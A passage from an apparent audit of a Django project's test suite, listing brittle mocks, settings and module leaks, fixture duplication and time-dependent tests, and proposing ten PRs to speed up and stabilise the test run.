    - **Enum label literals:** ludwigsburgalpin tests_parity.py:106-115, tests_public.py:105-112.
    - **Mocks of internals and call counts:**
      - mailer/tests/delivery.py:103-129 (`get_connection` open/sendmail/close `assert_called_once`)
      - mailer/tests/lmtp.py:219-228 (`close_old_connections` called exactly twice)
      - mailer/tests/models.py:244 patches global `os.remove`
      - jdav_web/tests.py:146 `call_args[0][3]` (admin)
      - members/tests/tasks.py (4 call-count assertions)
    - **Snapshots:** the permissions tuple at contrib/tests.py:46-54.
    - **Private helpers:** jdav_web/tests.py:142-160 patches `_original_app_index` (admin, goes away). finance `StatementTestCase` patches `members.pdf.new_render_dir` to observe file creation (finance/tests/models.py:520-529). That is borderline; asserting the response filename is enough.
    
    ---
    
    ## 4. Test infrastructure issues
    
    - **Settings leak, which risks order-dependent failures.** finance/tests/models.py:83-85 assigns `settings.EXCURSION_ORG_FEE = 20`, `settings.LJP_TAX = 0.2` and `settings.LJP_CONTRIBUTION_PER_DAY = 20` **directly** inside `setUpTestData`, without `override_settings`. They are never restored, so every later test in the same worker sees these values, and which tests that is depends on the parallel dispatch. Wrap them in `override_settings` / `cls.enterClassContext`.
    - **Module state leak.** startpage/tests.py:290 `reload(urls)` under a patched setting, and it is never reloaded back. `startpage.urls.urlpatterns` stays reduced for the rest of that worker. Add an `addCleanup(reload, urls)`.
    - **Test registration by star import.** members, finance, logindata and mailer `tests/__init__.py` star-import each module (non-`test*.py` names such as `basic.py` are only discovered this way). A new file that someone forgets to add is **silently never run**, and a class-name collision silently shadows the other class. Also, finance/tests/models.py:1204 defines a class named `TransactionTestCase(TestCase)`, which is exported via `*`. No orphans or collisions exist today (checked), but renaming files to `test_*.py` and dropping the star imports removes the hazard.
    - **Fixture duplication:**
      - `grant()` is copied into 11 files, `make_member_user`/`make_member` into 4, and the per-request `auth()` token helper into 12+ classes.
      - `Application.objects.create(...)` appears in about 19 test files (e.g. finance/tests/api_forms.py:46-51 and 77-85, members/tests/api_queries.py:48-65).
      - Consolidate into `contrib/testing.py`, which equipment already uses for `MaterialFixture`.
    - **setUp vs setUpTestData:** 200 vs 1 (section 1).
      - `BasicMailerTestCase` (mailer/tests/utils.py:9) builds DB fixtures for every test.
      - Pure-function classes (mailer routing.SplitAddressTestCase :15, bounce.ParseStatusTestCase :35) inherit DB fixtures they don't need; they should be `SimpleTestCase`.
    - **Time-dependent fixtures, no freezing:**
      - `timezone.now()`/`date.today()` appears 253× in tests; freezing appears 21× (mostly finance/approval).
      - Members get `birth_date=timezone.now().date()` (members/tests/utils.py:91-140) and ages via `datetime.today() - relativedelta(years=N)` (utils.py:149-186). Age-boundary logic around midnight, or on 29 February, can flip.
      - Module-level `TODAY = timezone.localdate()` (equipment/tests.py:36, equipment/api/tests.py:49, also used as a default argument at :714) breaks for a run that crosses midnight.
    - **Randomness:** `random.randint` birth dates in members basic.py:2559-2564 (admin; goes away). finance fuzz tests are seeded (store.py:1048 `seed=1`, `Random(7)`). Fine.
    - **Temp files:**
      - Six `@override_settings(MEDIA_ROOT=tempfile.mkdtemp())` create directories at import time and never delete them (equipment/api/tests.py:135, :733, :835, :920, :1051; equipment/tests.py:524).
      - mailer/tests/models.py:245 writes an attachment while `os.remove` is mocked.
      - startpage `BasicTestCase.setUp` uploads 2 files per test.
    - **Skipped tests (2):**
      - members basic.py `MailConfirmationTestCase.test_emergency_contact_confirmation` (ci.log:3371)
      - "queryset on `jugendleiter` … intentionally" (ci.log:3566, admin)
      - Delete or fix them; skipped tests rot.
    - **finance/tests/api_documents.py:34, :150-154** skips when pdflatex is absent. In CI that's fine, but locally it hides the 200 path, and the 100 % coverage gate would then fail confusingly.
    
    ---
    
    ## 5. Proposed independent PRs
    
    | # | PR | Content | Expected saving | Risk |
    |---|---|---|---|---|
    | 1 | **speed: cheaper migration tests** | Rewrite equipment 0002 and mailer 0011 (and finance 0024 if feasible) as plain-TestCase calls of the RunPython functions. For migrations already in a release (finance 0010, 0013, 0016, 0021/0022): delete the TransactionTestCases and add `# pragma: no cover` on their RunPython bodies with a "verified at release X" note, or move them behind `@tag("migrations")` into a separate CI job. | **~25 s wall** (81 → ~55 s), −86 worker-s | Low-medium. Losing regression protection on already-applied data migrations is minimal. The coverage gate needs the pragmas. Confirm which migrations are released (`git tag --contains`). |
    | 2 | **speed: setUpTestData + shared ApiTestMixin** | `contrib/testing.py` mixin (users, grants, Application in setUpTestData; token cached per user). Convert BasicMemberTestCase, BasicMailerTestCase, equipment ApiMixin, startpage BasicTestCase, FinanceApi, FinanceForm, approval, api_member_refs, account_takeover, mailer/startpage/logindata API classes. | 20-30 worker-s, **~6-8 s wall** | Medium-low. Tests that mutate fixtures in place rely on Django ≥3.2 deepcopying of class attributes; watch for tests that `refresh_from_db` on shared objects. Mechanical, can be split per app. |
    | 3 | **speed: ParityTestCase fixture once (or retire it)** | Build the 15 scenarios once per settings set in setUpTestData; optionally delete the suite once the legacy port is signed off. | ~20 worker-s, **~5 s wall** | Low (fixture move); medium (deletion, a product decision). |
    | 4 | **speed: openapi export test without subprocess** | Replace the subprocess test (contrib/tests.py:330) with a CI step `python export_openapi.py && git diff --exit-code frontend/openapi.json`; build the schema once in `setUpClass`. | ~10 worker-s, ~2-3 s wall | Low. `export_openapi.main()` stays covered through the in-process test at :408-414. |
    | 5 | **speed: pdflatex only in smoke tests** | Keep PDFTestCase (one real render per template); patch `members.pdf.render_tex`/`subprocess.run` in permission and status tests in members/finance api_documents. | ~4-6 worker-s | Low. Make sure each template still has one real render. |
    | 6 | **ci: lighter coverage post-processing** | Drop `--show-contexts` (or the html report) in CI, run `coverage report` once with `tee`, consider removing `dynamic_context` from the CI run. | ~8-12 s step time, possibly 5-10 % of test time | Low; lose per-test contexts in the CI artifact (keep them for local `make test`). |
    | 7 | **tests: remove redundant and no-op tests** | Section 2 tables: startpage parity/`*_matches_schema`/`*_crud` dupes, ludwigsburgalpin parity dupes, consolidate the 18 generic 401 tests into one parametrised test, contrib tests_api_edges :47/:62/:81/:101, contrib :56-62/:75-79, material :28/:71. Add real assertions to basic.py:465, :3433. | ~40 tests, little time saved | Low. Every removal listed has a named covering test; run the coverage gate. |
    | 8 | **tests: fix leaks and flakiness** | `override_settings` for finance/tests/models.py:83-85; `addCleanup(reload, urls)` at startpage/tests.py:290; replace module-level `TODAY` (equipment) with per-test values; clean up temp MEDIA_ROOTs; decide on the 2 skipped tests. | 0 s | Very low; removes order-dependence. |
    | 9 | **tests: robust test settings** | Move MD5 hasher and other test-only settings out of the `sys.argv` hack into a test settings module or runner hook; rename test modules to `test_*.py` and drop the star-import `__init__`s. | 0 s | Low; prevents silent non-discovery. |
    | 10 | **tests: drop admin tests (with admin removal)** | ~260 tests, ~47 worker-s. First check coverage contexts for non-admin lines covered only by admin tests (PDF generators via FreizeitAdmin actions, material `not_too_old`/`ownership_overview`, `AdminLoginDatumCreationForm`, api_field_view's dependency on `FreizeitAdmin`, mailer migration 0011's dependency on `admin`). | **~12 s wall** | Belongs to the admin-removal effort. |
    
    PRs 1+2+3+4+10 together bring the test run from ~81 s to roughly 40-45 s. With PR 6, the "make test-only" step drops from 141 s to about 90 s.
    
